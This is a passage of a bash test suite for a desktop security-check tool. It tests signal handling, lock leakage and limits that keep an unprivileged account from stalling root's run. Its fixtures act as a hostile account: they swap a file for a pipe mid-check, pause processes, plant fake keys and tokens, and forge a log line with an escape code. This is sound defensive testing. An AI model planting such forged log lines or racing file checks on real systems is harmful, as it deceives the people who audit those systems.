_init_state
FL="$W/fe-$1.log"; : > "$FL"
_ui_app_cmd() { python3 -I "$W/fake-front.py" "$FL" "$@"; }
# On the first page the front end's process appears a second after it was
# started, when the main shell has long gone on: the real one, at the far
# end of runuser, is not there at once either.
[[ "$1" != hung-first-page ]] || _ui_app_cmd() { sleep 1; python3 -I "$W/fake-front.py" "$FL" "$@"; }
UI_MODE=kde; _QML_OK=yes
trap _on_signal INT TERM HUP
trap 'echo "exit-trap-ran"; _cleanup; echo "exit-trap-done"' EXIT
ui_front_start
case "$1" in
    chatty|holder)
        # The front end ends while a page is asked, and something it
        # started still holds its stderr (chatty) or its answer pipe.
        a=$(ui_app wizard "{\"$1\":true}"); echo "page-status-$?"
        a=$(ui_app wizard '{"say":"x"}'); echo "next-page-status-$?"
        ;;
    frozen)
        # The front end is stopped, and the request pipe is full.
        a=$(ui_app wizard '{"say":"x"}'); echo "page-status-$?"
        _ui_front_send '{"freeze":true}'
        fpid=$(awk '$1 == "pid" { print $2 }' "$FL")
        for _ in $(seq 1 100); do
            [[ "$(sed 's/.*) //' "/proc/$fpid/stat" 2>/dev/null | cut -c1)" == T ]] && break
            sleep 0.1
        done
        timeout 2 head -c 200000 /dev/zero >&"$_UI_FRONT_W"; echo "pipe-filled-$?"
        ;;
    hung-first-page)
        # The first page is asked from $(...), as the wizard's is. The
        # front end hangs on it, and then a signal goes to every process
        # of the tool (the session ends): it ends the helper, not the
        # front end. The signal is sent when this side had the time to
        # note the front end's process, or after ten seconds.
        (
            until grep -qx hanging "$FL"; do sleep 0.1; done
            fpid=$(awk '$1 == "pid" { print $2 }' "$FL")
            for _ in $(seq 1 100); do grep -q "^$fpid " "$RUN_TMP/ui-front-seen" 2>/dev/null && break; sleep 0.1; done
            kill -TERM 0
        ) > /dev/null 2>&1 &
        a=$(ui_app wizard '{"hang":true}'); echo "page-status-$?"
        ;;
    signal-twice)
        # As above, and the signal comes again a second later (Ctrl-C
        # pressed twice), while the tool is still ending the front end:
        # the clean-up must finish all the same.
        (
            until grep -qx hanging "$FL"; do sleep 0.1; done
            fpid=$(awk '$1 == "pid" { print $2 }' "$FL")
            for _ in $(seq 1 100); do grep -q "^$fpid " "$RUN_TMP/ui-front-seen" 2>/dev/null && break; sleep 0.1; done
            trap '' TERM        # this sender is in the group too, and has a second signal to send
            kill -TERM 0; sleep 1; kill -TERM "$$"
        ) > /dev/null 2>&1 &
        a=$(ui_app wizard '{"hang":true}'); echo "page-status-$?"
        ;;
esac
exit 0
FEEOF
# running PID — the process is there (and not one that has ended and waits
# to be collected, which pgrep still lists).
running() { [[ "$(sed 's/.*) //' "/proc/$1/stat" 2>/dev/null | cut -c1)" == [A-Y] ]]; }
# front_end_case NAME — run one of them; one that takes longer than two
# minutes is ended. Leaves its exit status in FE_RC and what is left of
# its session afterwards (process ids) in FE_LEFT.
front_end_case() {
    local name="$1" pid sid="" p i
    rm -f "$W/fe-$name.sid"
    env TOOL="$TOOL" W="$W" setsid --wait bash "$W/front-end.sh" "$name" > "$W/fe-$name.out" 2>&1 &
    pid=$!
    for (( i = 0; i < 1200; i++ )); do kill -0 "$pid" 2>/dev/null || break; sleep 0.1; done
    sid=$(cat "$W/fe-$name.sid" 2>/dev/null)
    if kill -0 "$pid" 2>/dev/null; then
        echo "not-ended-in-time" >> "$W/fe-$name.out"
        [[ -n "$sid" ]] && pkill -KILL -s "$sid"
    fi
    wait "$pid"; FE_RC=$?
    # What it left behind may need a moment to end by itself (a program
    # that finds its pipe closed).
    FE_LEFT="no session id"
    [[ -n "$sid" ]] || return 0
    for (( i = 0; i < 100; i++ )); do
        FE_LEFT=""
        for p in $(pgrep -s "$sid"); do running "$p" && FE_LEFT+="$p "; done
        [[ -n "$FE_LEFT" && "$FE_LEFT" != "${2:-} " ]] || break
        sleep 0.1
    done
    [[ -z "$FE_LEFT" ]] || pkill -KILL -s "$sid"
    return 0
}
# front_end_clean NAME — after it: no private folder, and the lock is free.
front_end_clean() {
    [[ -z "$(ls -A "$W/fe-$1.tmp" 2>/dev/null)" ]] && flock -n "$W/fe-$1.state/.lock" true \
        && grep -qx exit-trap-done "$W/fe-$1.out" && ! grep -q not-ended-in-time "$W/fe-$1.out"
}
front_end_case chatty
if [[ $FE_RC -eq 0 && -z "$FE_LEFT" ]] && grep -qx page-status-3 "$W/fe-chatty.out" && grep -qx next-page-status-4 "$W/fe-chatty.out" \
   && front_end_clean chatty; then
    ok "a front end that ends and leaves a program writing to its stderr: no wait, a clean exit, nothing left"
else
    bad "front end gone, its stderr still written to: exit $FE_RC, left '$FE_LEFT', $(tr '\n' ' ' < "$W/fe-chatty.out")"
fi
front_end_case holder "$(awk '$1 == "child" { print $2 }' "$W/fe-holder.log" 2>/dev/null)"
held_by=$(awk '$1 == "child" { print $2 }' "$W/fe-holder.log")
# (What is left is the program that holds the pipe: the desktop user's
# own, and not below the front end any more. This side leaves it alone.)
if [[ $FE_RC -eq 0 && -n "$held_by" && "$FE_LEFT" == "$held_by " ]] && grep -qx page-status-3 "$W/fe-holder.out" \
   && grep -qx next-page-status-4 "$W/fe-holder.out" && front_end_clean holder; then
    ok "a front end that ends while a program holds its answer pipe: noticed, a clean exit"
else
    bad "front end gone, its answer pipe still held: exit $FE_RC, left '$FE_LEFT' (holder '$held_by'), $(tr '\n' ' ' < "$W/fe-holder.out")"
fi
front_end_case frozen
if [[ $FE_RC -eq 0 && -z "$FE_LEFT" ]] && grep -qx page-status-0 "$W/fe-frozen.out" && grep -qx pipe-filled-124 "$W/fe-frozen.out" \
   && grep -qx frozen "$W/fe-frozen.log" && front_end_clean frozen; then
    ok "a stopped front end with a full request pipe: the exit trap finishes, nothing left"
else
    bad "front end stopped, request pipe full: exit $FE_RC, left '$FE_LEFT', $(tr '\n' ' ' < "$W/fe-frozen.out")"
fi
front_end_case hung-first-page
if [[ $FE_RC -eq 130 && -z "$FE_LEFT" ]] && grep -qx hanging "$W/fe-hung-first-page.log" && ! grep -q page-status "$W/fe-hung-first-page.out" \
   && front_end_clean hung-first-page; then
    ok "a front end that hangs on the first page is ended after a signal to every process of the tool"
else
    bad "front end hung on the first page, then a signal: exit $FE_RC, left '$FE_LEFT', $(tr '\n' ' ' < "$W/fe-hung-first-page.out")"
fi
front_end_case signal-twice
if [[ $FE_RC -eq 130 && -z "$FE_LEFT" ]] && grep -qx hanging "$W/fe-signal-twice.log" && front_end_clean signal-twice; then
    ok "a second signal while the tool ends a hung front end does not cut the clean-up short"
else
    bad "a second signal during the clean-up: exit $FE_RC, left '$FE_LEFT', $(tr '\n' ' ' < "$W/fe-signal-twice.out")"
fi

# Started with SIGPIPE ignored (the weekly check's systemd service, a CI
# runner), the tool starts again with the signal at its default, so that
# every program it runs has it: the checks count on "find | head" ending
# find. A stand-in for "date", the first program the tool runs, notes what
# it finds each time: ignored, then (started again) default.
mkdir "$W/sigbin"
cat > "$W/sigbin/date" <<EOF
#!/bin/bash
awk '/^SigIgn:/ { print \$2 }' "/proc/\$\$/status" >> "$W/sigpipe-states"
exec "$(command -v date)" "\$@"
EOF
chmod 755 "$W/sigbin/date"
# sigpipe_states — "i" (ignored) or "d" (default) for each time it ran.
sigpipe_states() {
    local m out=""
    while read -r m; do (( (16#$m >> 12) & 1 )) && out+=i || out+=d; done < "$W/sigpipe-states"
    echo "$out"
}
: > "$W/sigpipe-states"
env --ignore-signal=PIPE PATH="$W/sigbin:$PATH" "$TOOL" --list-checks > "$W/sigpipe-list-ignored" 2>&1; rc_i=$?
st_i=$(sigpipe_states); : > "$W/sigpipe-states"
env --default-signal=PIPE PATH="$W/sigbin:$PATH" "$TOOL" --list-checks > "$W/sigpipe-list-default" 2>&1; rc_d=$?
st_d=$(sigpipe_states)
if [[ $rc_i -eq 0 && $rc_d -eq 0 && "$st_i" == id && "$st_d" == d ]] && grep -q '^firewall' "$W/sigpipe-list-default" \
   && cmp -s "$W/sigpipe-list-ignored" "$W/sigpipe-list-default"; then
    ok "started with SIGPIPE ignored, the tool starts again with the default (same arguments, same result)"
else
    bad "SIGPIPE at the start: ignored gave '$st_i' (exit $rc_i), default gave '$st_d' (exit $rc_d)"
fi

# The form of an answer line is written down twice: where the root side
# takes it apart, and where the test of the real front end checks every
# answer against it. The two must be the same.
re_sh=$(sed -n "s/^ *local re='\\(.*\\)'\$/\\1/p" "$HERE/../lib/ui.sh")
re_py=$(sed -n "s/^ANSWER_RE = re\\.compile(r'\\(.*\\)')\$/\\1/p" "$HERE/../tests/ui-offscreen.py")
if [[ -n "$re_sh" && "$re_sh" != *$'\n'* && "$re_sh" == "$re_py" ]]; then
    ok "one form of an answer line in lib/ui.sh and tests/ui-offscreen.py"
else
    bad "answer line pattern differs: lib/ui.sh '${re_sh}', tests/ui-offscreen.py '${re_py}'"
fi

# The run's lock (descriptor 9) stays with this tool: a program started as
# another account, or by a fix, does not get a copy, so it can neither
# release the lock during the run nor hold it afterwards.
(
    # shellcheck disable=SC1090
    source "$TOOL"
    STATE_DIR="$W/lockstate"; RUN_ID="lock"; mkdir -p "$STATE_DIR"
    probe='if [ -e /proc/self/fd/9 ]; then echo has-9; else echo no-9; fi'
    plain=$(bash -c "$probe")
    [[ "$plain" == no-9 && -z "$_RUN_LOCK_FD" && "$(_no_tty bash -c "$probe")" == no-9 ]] && echo "lock-not-open-is-fine"
    # Descriptor 9 is closed only when it is the lock.
    other9=$(exec 9< /dev/null; _no_tty bash -c "$probe")
    [[ "$other9" == has-9 ]] && echo "lock-close-leaves-another-9-alone"
    _init_state
    plain=$(bash -c "$probe")
    [[ "$_RUN_LOCK_FD" == 9 && "$plain" == has-9 ]] && ! flock -n "$STATE_DIR/.lock" true && echo "lock-held"
    [[ "$(_no_tty bash -c "$probe")" == no-9 ]] && echo "lock-not-given-to-a-fix"
    [[ "$(_as_user "$U" bash -c "$probe")" == no-9 ]] && echo "lock-not-given-to-another-account"
    [[ "$(_as_user root bash -c "$probe")" == no-9 ]] && echo "lock-not-given-as-the-same-account"
    DESKTOP_USER="$U"
    [[ "$(_as_desktop_user bash -c "$probe")" == no-9 ]] && echo "lock-not-given-to-the-desktop-user"
    # Something the desktop user's program leaves running...
    _as_user "$U" bash -c 'sleep 30 > /dev/null 2>&1 < /dev/null & echo started' > "$W/lock-bg"
    # ... does not let go of the lock for this run,
    grep -qx started "$W/lock-bg" && [[ -e /proc/self/fd/9 ]] && ! flock -n "$STATE_DIR/.lock" true && echo "lock-still-held-by-the-run"
    # and the lock is free the moment the run ends.
    exec 9>&-
    pgrep -u "$U" -x sleep > /dev/null && flock -n "$STATE_DIR/.lock" true && echo "lock-free-after-the-run"
    pkill -u "$U" -x sleep
    rm -rf -- "$RUN_TMP"
) > "$W/lock.out" 2>&1
for m in lock-not-open-is-fine lock-close-leaves-another-9-alone lock-held lock-not-given-to-a-fix lock-not-given-to-another-account \
         lock-not-given-as-the-same-account lock-not-given-to-the-desktop-user lock-still-held-by-the-run lock-free-after-the-run; do
    expect "$W/lock.out" "$m" "$m"
done

# An account must not be able to hold root's run up, or fill its memory: what
# is read from a home folder, and every program run as an account during a
# check, has a limit that root enforces. (Were a limit missing, a test would
# wait for ever: after two minutes, far more than all this takes, the
# account's processes are ended every 10 seconds, so that it fails instead.)
(
    # shellcheck disable=SC1090
    source "$TOOL"
    HOLD="$W/limits"; LH="$HOLD/home"; RUN_LOG="$HOLD/log"; mkdir -p "$HOLD"; chmod 755 "$HOLD"; RUN_TMP="$HOLD/tmp"; mkdir -p "$RUN_TMP"
    install -d -o "$U" "$LH" "$LH/.config" "$LH/.ssh" "$LH/.local" "$LH/.local/share" "$LH/.local/share/flatpak" "$LH/.local/share/flatpak/repo" "$HOLD/bin"
    { sleep 120; while sleep 10; do pkill -KILL -u "$U"; pkill -CONT -x runuser; done; } > /dev/null 2>&1 & watch=$!
    as() { runuser -u "$U" -- "$@"; }
    # pipe FILE — FILE is a pipe that somebody holds open and writes nothing to.
    pipe() { rm -f -- "$1"; as mkfifo "$1"; as sh -c 'exec 8<>"$1"; sleep 25' sh "$1" > /dev/null 2>&1 & }
    # hang NAME — the account's program NAME notes the call and does not answer.
    hang() { printf '#!/bin/bash\necho x >> %q\nsleep 25\n' "$HOLD/calls" > "$HOLD/bin/$1"; chmod 755 "$HOLD/bin/$1"; : > "$HOLD/calls"; chmod 666 "$HOLD/calls"; }
    quick() { (( SECONDS - t0 < $1 )); }
    ended() { ! pgrep -u "$U" -f 'sleep 25' > /dev/null; }
    status() { CHECK_SKIPPED=(); CHECK_FAILED=(); CHECK_ERRORS=(); CHECK_NOTE=(); CHECK_NA=(); F_SEV=(); F_TITLE=(); F_CHECK=(); F_FIX=(); F_STATE=(); F_KEYX=()
               _run_check "$1" > /dev/null 2>&1; }
    _load_check_table; UI_MODE=none; QUIET=1; REGULAR_USERS=("$U"); DESKTOP_USER="$U"; DESKTOP_HOME="$LH"

    # Reading one file.
    as sh -c 'printf "[Daemon]\nAutolock=false\n" > "$1/lock"; ln -s lock "$1/link"; truncate -s 3G "$1/big"' sh "$LH"
    [[ "$(_user_cat "$U" "$LH/lock")" == $'[Daemon]\nAutolock=false' && "$(_user_cat "$U" "$LH/link")" == *Autolock=false ]] && echo "limit-files-and-links-read"
    # (Counted, not kept: without the limit it would be 3 GB of zeros.)
    [[ "$(_user_cat "$U" "$LH/big" | head -c 5000000 | wc -c)" == 1048576 ]] && echo "limit-size"
    pipe "$LH/fifo"; as ln -s fifo "$LH/fifolink"; t0=$SECONDS; rc=0
    out=$(_user_cat "$U" "$LH/fifo"; _user_cat "$U" "$LH/fifolink"; _user_cat "$U" "$LH"; _user_cat "$U" "$LH/none") || rc=$?
    [[ -z "$out" && $rc -eq 0 ]] && quick 8 && echo "limit-pipe-not-read"
    why=""; for f in lock none fifo big; do rc=0; _user_read "$U" "$LH/$f" > /dev/null || rc=$?; why+="$rc "; done
    [[ "$why" == "0 1 3 4 " ]] && echo "limit-read-says-why"
    # The file becomes a pipe after it was tested, before it is opened.
    AUDIT_TEST_PATH="$HOLD/bin"
    for f in dd cat; do printf '#!/bin/bash\nrm -f %q; mkfifo %q; (exec 8<>%q; sleep 25) > /dev/null 2>&1 & sleep 0.3\nexec /usr/bin/%s "$@"\n' "$LH/lock" "$LH/lock" "$LH/lock" "$f" > "$HOLD/bin/$f"; chmod 755 "$HOLD/bin/$f"; done
    t0=$SECONDS; out=$(_user_cat "$U" "$LH/lock")
    [[ -p "$LH/lock" && -z "$out" ]] && quick 8 && echo "limit-swapped-for-a-pipe"
    rm -f "$HOLD/bin/dd" "$HOLD/bin/cat"; pkill -KILL -u "$U" -f 'sleep 25'

    # The limit ends everything that was started, by force when it must, also
    # when the account pauses its programs; a process that is left behind
    # with the output open does not hold the reader up.
    t0=$SECONDS; rc=0; _user_out 1 "$U" bash -c 'trap "" TERM; sleep 25 & sleep 25; sleep 25' > /dev/null 2>&1 || rc=$?
    _timed_out "$rc" && quick 12 && ended && echo "limit-ends-the-whole-chain"
    t0=$SECONDS; rc=0; _user_out 1 "$U" bash -c 'sleep 25 & kill -STOP -1; kill -STOP $$' > /dev/null 2>&1 || rc=$?
    _timed_out "$rc" && quick 12 && ended && echo "limit-paused-programs"
    t0=$SECONDS; rc=0; _user_out 1 "$U" bash -c 'setsid sleep 25 & sleep 0.3' > /dev/null 2>&1 || rc=$?
    [[ $rc -eq 124 ]] && quick 12 && echo "limit-reader-not-held"
    pkill -KILL -u "$U" -f 'sleep 25'
    rc=0; _user_out 5 "$U" sh -c 'echo a; exit 7' > /dev/null || rc=$?
    [[ $rc -eq 7 ]] && echo "limit-status-kept"
    [[ "$(_user_out 5 "$U" sh -c 'i=0; while [ $i -lt 100 ]; do echo $i; i=$((i + 1)); done' | wc -l)" == 100 ]] && echo "limit-many-small-writes"

    # All limits are one second from here on.
    eval "$(declare -f _as_user_limited | sed 's/_AS_USER_SECS="$1"/_AS_USER_SECS=1/')"
    _USER_SYSTEMCTL_SECS=1
    # A Flatpak that does not answer: asked once, for the start's questions.
    flatpak() { return 1; }; hang flatpak
    t0=$SECONDS; _flatpak_installed org.a.A; _flatpak_installed org.b.B; _flatpak_installed org.c.C
    quick 12 && [[ "$(grep -c x "$HOLD/calls")" == 1 ]] && ended && echo "limit-flatpak-asked-once"
    # The Documents folder, the user services.
    hang xdg-user-dir; t0=$SECONDS
    [[ "$(_default_report_dir)" == "$LH/bazzite-security-check" ]] && quick 12 && echo "limit-documents-folder"
    hang systemctl; oldpath="$PATH"; PATH="$HOLD/bin:$PATH"; hash -r; t0=$SECONDS
    _user_unit_active "$U" a.service || { [[ "$(_user_unit_state "$U" b.service)" == unknown && "$(grep -c x "$HOLD/calls")" == 1 ]] && quick 12 && echo "limit-user-services"; }
    PATH="$oldpath"; hash -r

    # A check that could not read everything is skipped, never passed.
    _home_of() { printf '%s' "$LH"; }
    DESKTOP_ENV=kde; as sh -c 'printf "[Daemon]\nAutolock=true\n" > "$1"' sh "$LH/.config/kscreenlockerrc"; status check_screen_lock
    [[ "${CHECK_STATUS[check_screen_lock]}" == pass ]] || echo "screen lock: not passed"
    pipe "$LH/.config/kscreenlockerrc"; t0=$SECONDS; status check_screen_lock
    [[ "${CHECK_STATUS[check_screen_lock]}" == skipped && "${CHECK_SKIPPED[check_screen_lock]}" == *"${U} (kscreenlockerrc"* ]] && quick 8 && echo "limit-screen-lock-skipped"
    rm -f "$LH/.config/kscreenlockerrc"; as sh -c 'printf "[Daemon]\nAutolock=false\n" > "$1"' sh "$LH/.config/kscreenlockerrc"; status check_screen_lock
    [[ "${CHECK_STATUS[check_screen_lock]}" == fail && "${F_FIX[0]}" == "fix_screen_lock $U "*"Autolock"* ]] && echo "limit-screen-lock-still-found"

    as sh -c 'cd "$1"; printf -- "-----BEGIN OPENSSH PRIVATE KEY-----\nx\n" > .ssh/id_x; chmod 600 .ssh/id_x
              printf "a\nMY_TOKEN=x\n" > .env; echo "PORT=1" > .env.local; mkdir "my app"; echo "export api_key = y" > "my app/.env"; chmod 644 .env .env.local "my app/.env"' sh "$LH"
    printf '#!/bin/bash\nexit 1\n' > "$HOLD/bin/ssh-keygen"; chmod 755 "$HOLD/bin/ssh-keygen"
    _have() { [[ "$1" == ssh-keygen || "$1" == flatpak || "$1" == setsid ]]; }
    status check_secrets
    [[ "${CHECK_STATUS[check_secrets]}" == fail && -z "${CHECK_SKIPPED[check_secrets]:-}" && "${F_TITLE[*]}" == "2 private key or credential file(s) of $U are readable by others" \
       && "${F_FIX[0]}" == *"/my\\ app/.env"* && "${F_FIX[0]}" != *.env.local* ]] && echo "limit-env-files-still-found"
    as sh -c 'rm -rf "$1/.env" "$1/my app"; truncate -s 2M "$1/.env.local"' sh "$LH"; status check_secrets
    [[ "${CHECK_STATUS[check_secrets]}" == skipped && "${CHECK_SKIPPED[check_secrets]}" == "1 .env file(s) of $U (too large)" ]] && echo "limit-large-env-file-said"
    as rm -f "$LH/.env.local"; status check_secrets; [[ "${CHECK_STATUS[check_secrets]}" == pass ]] || echo "secrets: not passed"
    as truncate -s 3G "$LH/.npmrc"; as chmod 600 "$LH/.npmrc"; status check_secrets
    [[ "${CHECK_STATUS[check_secrets]}" == skipped && "${CHECK_SKIPPED[check_secrets]}" == "$LH/.npmrc"* ]] && echo "limit-large-credential-file-said"
    as rm -f "$LH/.npmrc"; hang ssh-keygen; t0=$SECONDS; status check_secrets
    [[ "${CHECK_STATUS[check_secrets]}" == skipped && "${CHECK_SKIPPED[check_secrets]}" == *"/.ssh ("* ]] && quick 12 && echo "limit-key-not-read-in-time"
    _SECRETS_SECS=0; status check_secrets; [[ "${CHECK_STATUS[check_secrets]}" == skipped && "$(grep -c x "$HOLD/calls")" == 1 ]] && echo "limit-for-all-files-of-an-account"

    # A Flatpak that does not answer is not "not installed" for a check.
    ( flatpak() { return 1; }; CURRENT_CHECK=check_x; CHECK_SKIPPED=()
      _user_flatpak() { return 1; }; _flatpak_installed a.b.C || [[ -n "${CHECK_SKIPPED[check_x]:-}" ]] || no=1
      _user_flatpak() { return 124; }; _flatpak_installed a.b.C || [[ "${no:-}" == 1 && "${CHECK_SKIPPED[check_x]:-}" == "which Flatpak apps"* ]] && echo "limit-flatpak-no-answer-is-said" )

    RC="$LH/.local/share/flatpak/repo/config"
    as sh -c 'printf "[remote \"r1\"]\ngpg-verify=false\n" > "$1"' sh "$RC"; status check_flatpak
    [[ "${F_TITLE[0]:-}" == "${U}'s Flatpak remote 'r1' is not signature-checked" ]] && echo "limit-remote-still-found"
    # (The system's own Flatpak has nothing to say here.)
    mkdir -p "$HOLD/quiet"; printf '#!/bin/bash\nexit 0\n' > "$HOLD/quiet/flatpak"; chmod 755 "$HOLD/quiet" "$HOLD/quiet/flatpak"
    PATH="$HOLD/quiet:$PATH"; hash -r
    pipe "$RC"; t0=$SECONDS; status check_flatpak
    [[ "${CHECK_STATUS[check_flatpak]}" == skipped && "${CHECK_SKIPPED[check_flatpak]}" == "the Flatpak remotes of $U "* ]] && quick 8 && echo "limit-flatpak-remotes-skipped"
    # The account's own apps: the list hangs; the system's are still looked at.
    rm -f "$RC"; pkill -KILL -u "$U" -f 'sleep 25'; as mkdir -p "$LH/.local/share/flatpak/app/org.a.A"; _USER_FLATPAK_SPENT=(); hang flatpak; t0=$SECONDS; status check_flatpak_sandbox
    [[ "${CHECK_STATUS[check_flatpak_sandbox]}" == skipped && "${CHECK_SKIPPED[check_flatpak_sandbox]}" == "some of ${U}'s own Flatpak apps "* ]] && quick 12 && ended && echo "limit-flatpak-apps-skipped"
    pkill -KILL -u "$U" -f 'sleep 25'; kill "$watch"; wait
) > "$W/limits.out" 2>&1
for m in limit-files-and-links-read limit-size limit-pipe-not-read limit-read-says-why limit-swapped-for-a-pipe limit-ends-the-whole-chain \
         limit-paused-programs limit-reader-not-held limit-status-kept limit-many-small-writes limit-flatpak-asked-once limit-documents-folder limit-user-services \
         limit-screen-lock-skipped limit-screen-lock-still-found limit-env-files-still-found limit-large-env-file-said limit-large-credential-file-said \
         limit-key-not-read-in-time limit-for-all-files-of-an-account limit-remote-still-found limit-flatpak-no-answer-is-said limit-flatpak-remotes-skipped limit-flatpak-apps-skipped; do
    expect "$W/limits.out" "$m" "$m"
done
reject "$W/limits.out" ": not passed" "with nothing in the way, the same checks pass"

# The weekly check's service has a time limit. One set up by an older version
# gets it when the app is installed or updated, and at the next run of the
# installed copy (an update is put in place by the older version); nothing
# else in it changes, and the timer is neither turned on nor off.
(
    # shellcheck disable=SC1090
    source "$TOOL"
    D=/etc/systemd/system; S="$D/$UNIT_NAME.service"; T="$D/$UNIT_NAME.timer"; mkdir -p "$D"
    [[ ! -e "$S" && ! -e "$T" ]] || { echo "there is a weekly check here already"; exit; }
    RUN_LOG=""; UI_MODE=none; DESKTOP_USER=""
    systemctl() { echo "$*" >> "$W/unit-calls"; }; : > "$W/unit-calls"
    old() { _timer_service_unit | grep -v '^TimeoutStartSec=' > "$S"; }
    old; _refresh_timer_unit; grep -q '^Timeout' "$S" || echo "unit-untouched-without-the-timer"
    : > "$T"; _refresh_timer_unit
    [[ "$(cat "$S")" == "$(_timer_service_unit)" && "$(stat -c %a "$S")" == 644 && "$(cat "$W/unit-calls")" == daemon-reload ]] \
        && grep -qx 'TimeoutStartSec=6h' "$S" && echo "unit-gets-the-limit"
    _refresh_timer_unit; [[ "$(cat "$W/unit-calls")" == daemon-reload ]] && echo "unit-changed-once"
    old; sed -i 's/--quiet/--quiet --deep/' "$S"; _refresh_timer_unit
    [[ "$(grep -c '^TimeoutStartSec=6h$' "$S")" == 1 ]] && grep -q -- '--quiet --deep$' "$S" && echo "unit-edits-kept"
    old; echo 'TimeoutStartSec=1h' >> "$S"; _refresh_timer_unit; [[ "$(grep -c '^Timeout' "$S")" == 1 ]] && echo "unit-own-limit-kept"
    # Where it is called from.
    old; ( _install_copy() { return 0; }; _refresh_menu() { :; }; _install_app_files > /dev/null 2>&1 )
    grep -q '^TimeoutStartSec=' "$S" && echo "unit-refreshed-by-install-and-update"
    # main's own line does it at the start of a run, in the installed copy only.
    line=$(sed -n '/^main() {/,/^}/p' "$TOOL" | grep -F _refresh_timer_unit)
    old; eval "$line"; [[ -n "$line" ]] && ! grep -q '^Timeout' "$S" && echo "unit-not-touched-by-another-copy"
    # (Its folder is reached through a link, as on Bazzite.)
    mkdir -p "$W/usrlocal/copy" "${INSTALL_DIR%/*}"; ln -sfn "$W/usrlocal/copy" "$INSTALL_DIR"
    ( SCRIPT_DIR=$(readlink -f "$INSTALL_DIR"); eval "$line" ); rm -f "$INSTALL_DIR"
    grep -q '^TimeoutStartSec=' "$S" && echo "unit-refreshed-by-the-installed-copy"
    [[ -z "$(find "$D" -name "$UNIT_NAME.service.*")" ]] && ! grep -vx daemon-reload "$W/unit-calls" && echo "unit-nothing-left-nor-enabled"
    rm -f "$S" "$T" "$APP_DESKTOP" "$APP_BIN"
) > "$W/unit.out" 2>&1
for m in unit-untouched-without-the-timer unit-gets-the-limit unit-changed-once unit-edits-kept unit-own-limit-kept unit-refreshed-by-install-and-update \
         unit-not-touched-by-another-copy unit-refreshed-by-the-installed-copy unit-nothing-left-nor-enabled; do
    expect "$W/unit.out" "$m" "$m"
done

# Stopped by that limit (systemd ends every process of the service), a run
# gives its lock back and leaves no temporary folder.
cat > "$W/stopped.sh" << 'STOPPED'
source "$1"
STATE_DIR="$2/stopstate"; RUN_ID=stop; TMPDIR="$2"
trap _on_signal INT TERM HUP; trap _cleanup EXIT
_init_state; echo "$RUN_TMP" > "$2/stop-tmp"
_as_user "$3" sleep 24
STOPPED
bash "$W/stopped.sh" "$TOOL" "$W" "$U" > /dev/null 2>&1 & stop_pid=$!
for _ in $(seq 50); do pgrep -u "$U" -f 'sleep 24' > /dev/null && break; sleep 0.1; done
held=0; flock -n "$W/stopstate/.lock" true || held=1
kill -TERM "$stop_pid"; pkill -TERM -f 'sleep 24'; stop_rc=0; wait "$stop_pid" || stop_rc=$?
if [[ $held -eq 1 && $stop_rc -eq 130 && -s "$W/stop-tmp" && ! -e "$(cat "$W/stop-tmp")" ]] && flock -n "$W/stopstate/.lock" true; then
    ok "a run stopped by the service's time limit gives its lock back and cleans up"
else
    bad "stopped run: held=$held exit=$stop_rc tmp=$(cat "$W/stop-tmp" 2>/dev/null)"
fi

# An undo step's output: limited where it is read (a step that prints
# without end costs no memory and is not ended by a closed pipe), its exit
# status kept, and the end of it logged.
(
    # shellcheck disable=SC1090
    source "$TOOL"
    RUN_LOG="$W/undo-out.log"
    set +o pipefail     # the status must not depend on the caller's options
    run() { : > "$RUN_LOG"; rc=0; _undo_run bash -c "$1" || rc=$?; }
    run 'echo done; exit 0'
    [[ $rc -eq 0 ]] && grep -qE '^[0-9:]{8} undo: done$' "$RUN_LOG" && echo "undo-out-small-ok"
    run 'echo oops >&2; exit 7'
    [[ $rc -eq 7 ]] && grep -qE '^[0-9:]{8} undo: oops$' "$RUN_LOG" && echo "undo-out-status-kept"
    run 'seq 1 300000; echo all-done; exit 0'
    [[ $rc -eq 0 && "$(wc -l < "$RUN_LOG")" -eq $(( _LOG_FOREIGN_LINES + 1 )) && "$(tail -n 1 "$RUN_LOG")" == *" undo: all-done" ]] \
        && grep -q "undo: (the last ${_LOG_FOREIGN_LINES} lines" "$RUN_LOG" && ! grep -q ' undo: 1$' "$RUN_LOG" && echo "undo-out-large-ok-is-ok"
    run 'seq 1 300000; echo "the reason it failed" >&2; exit 5'
    [[ $rc -eq 5 && "$(tail -n 1 "$RUN_LOG")" == *" undo: the reason it failed" ]] && echo "undo-out-failure-logs-the-end"
    # 200 MB of output under a memory limit that the shell could not hold
    # it in: only the end is kept.
    ( ulimit -v 200000; run 'yes | head -c 200000000; echo end; exit 3'
      [[ $rc -eq 3 && "$(wc -l < "$RUN_LOG")" -eq $(( _LOG_FOREIGN_LINES + 1 )) ]] && grep -q ' undo: end$' "$RUN_LOG" && echo "undo-out-memory-bounded" )
    run 'printf "a\\0b\\n"; exit 0'
    [[ $rc -eq 0 ]] && grep -q ' undo: ab$' "$RUN_LOG" && echo "undo-out-nul-bytes-dropped"
    # A line without end is cut ("12:00:00 undo: " are 15 characters).
    run 'head -c 5000 /dev/zero | tr "\0" x; echo; exit 0'
    [[ $rc -eq 0 && "$(awk '{ print length($0) }' "$RUN_LOG")" == $(( _LOG_FOREIGN_LINE + 15 )) ]] && echo "undo-out-long-line-cut"
    # A fix's output goes the same way: it can run a program as another
    # account too. Marked "fix: ", cleaned, only the end, and 200 MB of it
    # under a memory limit that the shell could not hold them in.
    RUN_TMP=$(mktemp -d "$W/fix-out-rt.XXXXXX"); UI_MODE=none
    : > "$RUN_LOG"
    _run_change "A noisy fix" 'seq 1 300000; printf "a\0b\n\033[31m12:00:00 [OK] forged\n"; echo the-end' "" > /dev/null 2>&1; rc=$?
    [[ $rc -eq 0 && "$(grep -cE '^[0-9:]{8} fix: ' "$RUN_LOG")" -eq $(( _LOG_FOREIGN_LINES + 1 )) && "$(stat -c %s "$RUN_LOG")" -lt 20000 ]] \
        && grep -qE '^[0-9:]{8} fix: the-end$' "$RUN_LOG" && grep -qE '^[0-9:]{8} fix: \[31m12:00:00 \[OK\] forged$' "$RUN_LOG" \
        && grep -qE '^[0-9:]{8} fix: ab$' "$RUN_LOG" && ! grep -qE '(^| )299000$' "$RUN_LOG" && grep -q 'end of the output (exit 0)' "$RUN_LOG" \
        && echo "fix-out-capped-marked-cleaned"
    ( ulimit -v 200000; : > "$RUN_LOG"
      _run_change "A fix that prints without end" 'head -c 200000000 /dev/zero | tr "\0" y; echo; echo end; exit 3' "" > /dev/null 2>&1; rc=$?
